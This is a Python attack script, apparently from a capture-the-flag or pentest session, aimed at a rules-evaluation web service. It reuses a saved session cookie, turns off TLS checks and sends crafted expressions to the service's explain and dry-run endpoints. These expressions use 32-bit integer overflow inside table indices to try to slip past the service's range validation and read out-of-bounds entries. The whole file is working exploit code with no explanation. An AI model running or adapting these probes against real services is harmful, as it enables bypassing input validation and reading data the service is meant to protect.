import re, requests, urllib3
urllib3.disable_warnings()
BASE="https://floor-plan-dabf93cbcbe1.136-85-90-197.sslip.io"
cj=open("/tmp/opencode/fp/cj.txt").read(); m=re.search(r'tariff\s+(\S+)', cj)
s=requests.Session(); s.verify=False; s.cookies.set("tariff", m.group(1))
def show(src, drylist=None):
    r=s.post(BASE+"/api/rules/explain", json={"source":src}, timeout=20)
    try: d=r.json()
    except: d={"error":r.text[:100]}
    print("SRC:",src.replace("\n"," | "))
    if not d.get("ok"): print("   REJECT:",d.get("errors") or d.get("error"))
    else:
        print("   OK iv:",d["steps"][-1]["nodes"][-1]["iv"])
    if drylist:
      for dry in drylist:
        rr=s.post(BASE+"/api/rules/dryrun", json={"source":src,"inputs":dry}, timeout=20)
        try: j=rr.json()
        except: j=rr.text[:100]
        print("   DRY",dry,"->",j)
    print()
print("### intermediate overflow sanity ###")
show("return (2147483647 + 1) - 2147483647")
show("return 0 * (2147483647 + 1)")
show("return if 1 < 0 then 2147483647 + 1 else 5")
show("return min(2147483647 + 1, 5)")
show("return (2147483647 + 1) % 5")
show("return abs(2147483647 + 1)")
print("### intermediate overflow INSIDE tbl index ###")
show("return tbl[(2147483647 + 1) - 2147483647]",[{}])
show("return tbl[(2147483647 * 2) % 128]",[{}])
show("return tbl[(2147483647 + 1) % 128 + 0]",[{}])
show("return tbl[((2147483647 + 1) - 2147483647) % 128]",[{}])
show("return tbl[(2147483647 + 1) - 2000000000]",[{}])
show("return tbl[(2000000000 + 2000000000) - 2000000000 - 2000000000 + 5]",[{}])
show("return tbl[(2147483647 * 2147483647) % 128]",[{}])
print("### with inputs ###")
show("input a: 2147483647..2147483647\nreturn tbl[(a + 1) - a]",[{"a":"2147483647"}])
show("input a: 0..2147483647\nreturn tbl[(a * 2 - a * 2) + 5]",[{"a":"2147483647"}])
